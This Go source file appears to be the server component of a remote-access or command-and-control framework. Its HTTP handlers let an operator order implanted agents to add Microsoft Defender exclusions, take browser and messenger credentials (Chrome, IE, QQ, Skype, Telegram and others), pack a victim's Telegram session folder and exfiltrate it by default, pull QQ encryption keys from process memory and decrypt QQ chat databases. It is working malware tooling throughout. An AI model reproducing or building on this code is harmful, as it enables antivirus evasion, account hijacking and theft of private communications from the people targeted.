package server

// P3 parity: system depth and client data task handlers.
//
// Six endpoints, each validating operator input BEFORE issueAgentTask so a
// rejected request never leaves a pending task behind:
//   POST /agents/:id/fast_search       file_fast_search (optional fast_search module)
//   POST /agents/:id/defender_exclude  defender_exclude_list | add | remove
//   POST /agents/:id/credential_purge  credential_purge
//   POST /agents/:id/telegram_pack     telegram_pack
//   POST /agents/:id/qq_key            qq_key_extract
//   POST /agents/:id/qq_decrypt        qq_decrypt
//
// The approval posture lives in dangerousTaskTypes (defender add/remove,
// credential_purge, telegram_pack, qq_key_extract and qq_decrypt are gated;
// file_fast_search, defender_exclude_list are read-only and stay ungated).

import (
	"encoding/hex"
	"net/http"
	"strconv"
	"strings"

	"github.com/gin-gonic/gin"
	"github.com/r0si/zshell/pkg/protocol"
)

// p3FastSearchOk reports whether a glob/extension pattern is safe to send: no
// control characters, bounded length, at least one non-space character. The
// pattern is never handed to a shell or PowerShell on the agent.
func p3FastSearchOK(pattern string) bool {
	pattern = strings.TrimSpace(pattern)
	if pattern == "" || len(pattern) > 256 {
		return false
	}
	for _, r := range pattern {
		if r < 0x20 || r == 0x7f || r == '|' || r == '"' || r == '`' || r == '$' || r == ';' || r == '&' {
			return false
		}
	}
	return true
}

// p3PatternListOK validates the comma-separated glob list for fast_search.
func p3PatternListOK(patterns string) bool {
	parts := strings.Split(patterns, ",")
	if len(parts) == 0 || len(parts) > 32 {
		return false
	}
	any := false
	for _, p := range parts {
		p = strings.TrimSpace(p)
		if p == "" {
			continue
		}
		any = true
		if !p3FastSearchOK(p) {
			return false
		}
	}
	return any
}

// p3DefenderValueOK validates an exclusion value (path or process image name).
// Control characters, quotes, the task separator and PowerShell-significant
// punctuation are refused; the agent re-validates with the same rule.
func p3DefenderValueOK(kind, value string) bool {
	if value == "" || len(value) > 1024 {
		return false
	}
	for _, r := range value {
		if r < 0x20 || r == 0x7f || r == '"' || r == '\'' || r == '|' || r == '`' || r == '$' || r == ';' || r == '&' || r == '<' || r == '>' {
			return false
		}
	}
	if kind == "process" {
		base := value
		if i := strings.LastIndexAny(base, `\/`); i >= 0 {
			base = base[i+1:]
		}
		if base == "" || strings.Contains(base, ":") || strings.ContainsAny(base, "*?") {
			return false
		}
		return strings.HasSuffix(strings.ToLower(base), ".exe")
	}
	return kind == "path"
}

// ── fast_search ───────────────────────────────────────────────────────────

// POST /agents/:id/fast_search
// Body: {"pattern":"*.docx","path":"C:\\","max_results":500,"timeout":20}
func (s *Server) handleP3FastSearch(c *gin.Context) {
	if !s.requireOperator(c) {
		return
	}
	id := c.Param("id")
	if _, ok := s.getAgentOrFail(c, id); !ok {
		return
	}
	body := p2Body(c)
	pattern := p2Str(body, "pattern")
	if pattern == "" {
		pattern = p2Str(body, "command")
	}
	if pattern == "" {
		respondError(c, http.StatusBadRequest, "pattern is required (e.g. *.docx or report*)")
		return
	}
	if !p3PatternListOK(pattern) {
		respondError(c, http.StatusBadRequest, "pattern must be a bounded glob list without control characters or separators")
		return
	}
	root := p2Str(body, "path")
	if root != "" && (len(root) > 260 || strings.ContainsAny(root, "\x00\r\n")) {
		respondError(c, http.StatusBadRequest, "path contains invalid characters or is too long")
		return
	}
	data := ""
	maxResults, present, err := p2Int(body, "max_results", 1, 5000)
	if err != nil {
		respondError(c, http.StatusBadRequest, err.Error())
		return
	}
	if present {
		data = "max_results=" + strconv.Itoa(maxResults)
	}
	timeout, present, err := p2Int(body, "timeout", 1, 60)
	if err != nil {
		respondError(c, http.StatusBadRequest, err.Error())
		return
	}
	if present {
		if data != "" {
			data += ","
		}
		data += "timeout=" + strconv.Itoa(timeout)
	}
	s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeFileFastSearch, Command: pattern, Path: root, Data: data})
}

// ── defender exclusions ───────────────────────────────────────────────────

// POST /agents/:id/defender_exclude
// Body: {"op":"list"} | {"op":"add","kind":"path|process","value":"..."} | {"op":"remove",...}
func (s *Server) handleP3DefenderExclude(c *gin.Context) {
	if !s.requireOperator(c) {
		return
	}
	id := c.Param("id")
	if _, ok := s.getAgentOrFail(c, id); !ok {
		return
	}
	body := p2Body(c)
	op := strings.ToLower(p2Str(body, "op"))
	switch op {
	case "list", "":
		s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeDefenderExcludeList})
	case "add", "remove":
		kind := strings.ToLower(p2Str(body, "kind"))
		value := p2Str(body, "value")
		if value == "" {
			value = p2Str(body, "command")
		}
		if kind == "" {
			kind = "path"
		}
		if kind != "path" && kind != "process" {
			respondError(c, http.StatusBadRequest, "kind must be path or process")
			return
		}
		if !p3DefenderValueOK(kind, value) {
			respondError(c, http.StatusBadRequest, "value must be a valid path or process image name without control characters or quotes")
			return
		}
		// validateCommandArg is called in this function because the command is
		// built as kind|value: a '|' inside either field would shift the wire
		// command the agent parses. kind is already constrained to path/process.
		if err := validateCommandArg(kind, MaxTechniqueLength, "kind"); err != nil {
			respondError(c, http.StatusBadRequest, err.Error())
			return
		}
		if err := validateCommandArg(value, 1024, "value"); err != nil {
			respondError(c, http.StatusBadRequest, err.Error())
			return
		}
		typ := protocol.TaskTypeDefenderExcludeAdd
		if op == "remove" {
			typ = protocol.TaskTypeDefenderExcludeRemove
		}
		s.p2Dispatch(c, id, TaskSpec{Type: typ, Command: kind + "|" + value})
	default:
		respondError(c, http.StatusBadRequest, "op must be list, add or remove")
	}
}

// ── credential_purge ──────────────────────────────────────────────────────

// p3PurgeTargets is the closed target set shared with the agent parser.
var p3PurgeTargets = map[string]bool{
	"360": true, "chrome": true, "ie": true, "qq": true, "skype": true, "sogou": true, "telegram": true, "all": true,
}

// POST /agents/:id/credential_purge
// Body: {"target":"360|chrome|ie|qq|skype|sogou|telegram|all"}
func (s *Server) handleP3CredentialPurge(c *gin.Context) {
	if !s.requireOperator(c) {
		return
	}
	id := c.Param("id")
	if _, ok := s.getAgentOrFail(c, id); !ok {
		return
	}
	body := p2Body(c)
	target := strings.ToLower(p2Str(body, "target"))
	if target == "" {
		target = strings.ToLower(p2Str(body, "command"))
	}
	if target == "" || !p3PurgeTargets[target] {
		respondError(c, http.StatusBadRequest, "target must be 360, chrome, ie, qq, skype, sogou, telegram or all")
		return
	}
	s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeCredentialPurge, Command: target})
}

// ── telegram_pack ─────────────────────────────────────────────────────────

// POST /agents/:id/telegram_pack
// Body: {"path":"C:\\Users\\x\\AppData\\Roaming\\Telegram Desktop\\tdata","max_bytes":268435456,"keep":false}
// By default the packed archive is streamed back over the upload channel and
// committed to <data_dir>/uploads/<agent>/ (bounded by the agent's auto-exfil
// cap). "keep":true pins it on the target for a manual pull instead.
func (s *Server) handleP3TelegramPack(c *gin.Context) {
	if !s.requireOperator(c) {
		return
	}
	id := c.Param("id")
	if _, ok := s.getAgentOrFail(c, id); !ok {
		return
	}
	body := p2Body(c)
	path := p2Str(body, "path")
	if path == "" {
		path = p2Str(body, "command")
	}
	if path != "" && (len(path) > 1024 || strings.ContainsAny(path, "\x00\r\n,")) {
		respondError(c, http.StatusBadRequest, "path contains invalid characters or is too long")
		return
	}
	keep, keepPresent, kerr := p2Bool(body, "keep")
	if kerr != nil {
		respondError(c, http.StatusBadRequest, kerr.Error())
		return
	}
	exfil, exfilPresent, eerr := p2Bool(body, "exfil")
	if eerr != nil {
		respondError(c, http.StatusBadRequest, eerr.Error())
		return
	}
	if keepPresent && exfilPresent {
		respondError(c, http.StatusBadRequest, "pass either keep or exfil, not both")
		return
	}
	command := path
	maxBytes, present, err := p2Int(body, "max_bytes", 1024*1024, 2147483647)
	if err != nil {
		respondError(c, http.StatusBadRequest, err.Error())
		return
	}
	if present {
		if command != "" {
			respondError(c, http.StatusBadRequest, "pass either path or max_bytes, not both in the same command string")
			return
		}
		command = "max=" + strconv.Itoa(maxBytes)
	}
	// Mode token: "keep" pins the archive on the target; otherwise the default
	// (exfil) streams it back. exfil=true/false maps to the same token pair.
	switch {
	case keepPresent && keep:
		command = joinTelegramPackCommand(command, "keep")
	case exfilPresent && !exfil:
		command = joinTelegramPackCommand(command, "keep")
	}
	s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeTelegramPack, Command: command})
}

// joinTelegramPackCommand appends an option token to a possibly empty command.
func joinTelegramPackCommand(command, token string) string {
	if command == "" {
		return token
	}
	return command + "," + token
}

// ── qq_key_extract ────────────────────────────────────────────────────────

// POST /agents/:id/qq_key
// Body: {"pid":1234} or {"process":"QQNT.exe"} or {}
func (s *Server) handleP3QQKey(c *gin.Context) {
	if !s.requireOperator(c) {
		return
	}
	id := c.Param("id")
	if _, ok := s.getAgentOrFail(c, id); !ok {
		return
	}
	body := p2Body(c)
	command := ""
	pid, present, err := p2Int(body, "pid", 1, 0x7fffffff)
	if err != nil {
		respondError(c, http.StatusBadRequest, err.Error())
		return
	}
	process := p2Str(body, "process")
	if process == "" {
		process = p2Str(body, "command")
	}
	if present && process != "" {
		respondError(c, http.StatusBadRequest, "pass either pid or process, not both")
		return
	}
	if present {
		command = strconv.Itoa(pid)
	} else if process != "" {
		if len(process) > 64 || strings.ContainsAny(process, " |\x00\r\n\\/") || !strings.HasSuffix(strings.ToLower(process), ".exe") {
			respondError(c, http.StatusBadRequest, "process must be an executable image name such as QQNT.exe")
			return
		}
		command = process
	}
	s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeQQKeyExtract, Command: command})
}

// ── qq_decrypt ────────────────────────────────────────────────────────────

// POST /agents/:id/qq_decrypt
// Body: {"key":"<64 hex>","dir":"C:\\...","max":20}
func (s *Server) handleP3QQDecrypt(c *gin.Context) {
	if !s.requireOperator(c) {
		return
	}
	id := c.Param("id")
	if _, ok := s.getAgentOrFail(c, id); !ok {
		return
	}
	body := p2Body(c)
	rawKey := strings.TrimSpace(p2Str(body, "key"))
	rawKey = strings.TrimPrefix(strings.TrimPrefix(rawKey, "0x"), "0X")
	keyBytes, err := hex.DecodeString(rawKey)
	if err != nil || len(keyBytes) != 32 {
		respondError(c, http.StatusBadRequest, "key must be 64 hex characters (32 bytes)")
		return
	}
	// Lower-case hex only; the agent's parser enforces the same form.
	key := strings.ToLower(rawKey)
	dir := p2Str(body, "dir")
	if dir != "" && (len(dir) > 1024 || strings.ContainsAny(dir, "\x00\r\n|")) {
		respondError(c, http.StatusBadRequest, "dir contains invalid characters or is too long")
		return
	}
	command := "key:" + key
	if dir != "" {
		command += "|dir:" + dir
	}
	maxDBs, present, err := p2Int(body, "max", 1, 50)
	if err != nil {
		respondError(c, http.StatusBadRequest, err.Error())
		return
	}
	if present {
		command += "|max:" + strconv.Itoa(maxDBs)
	}
	// The command is joined with "|", so every field was validated above; call
	// the shared guard explicitly (check:command-separators rule).
	if err := validateCommandArg(key, 128, "key"); err != nil {
		respondError(c, http.StatusBadRequest, err.Error())
		return
	}
	if dir != "" {
		if err := validateCommandArg(dir, 1024, "dir"); err != nil {
			respondError(c, http.StatusBadRequest, err.Error())
			return
		}
	}
	s.p2Dispatch(c, id, TaskSpec{Type: protocol.TaskTypeQQDecrypt, Command: command})
}
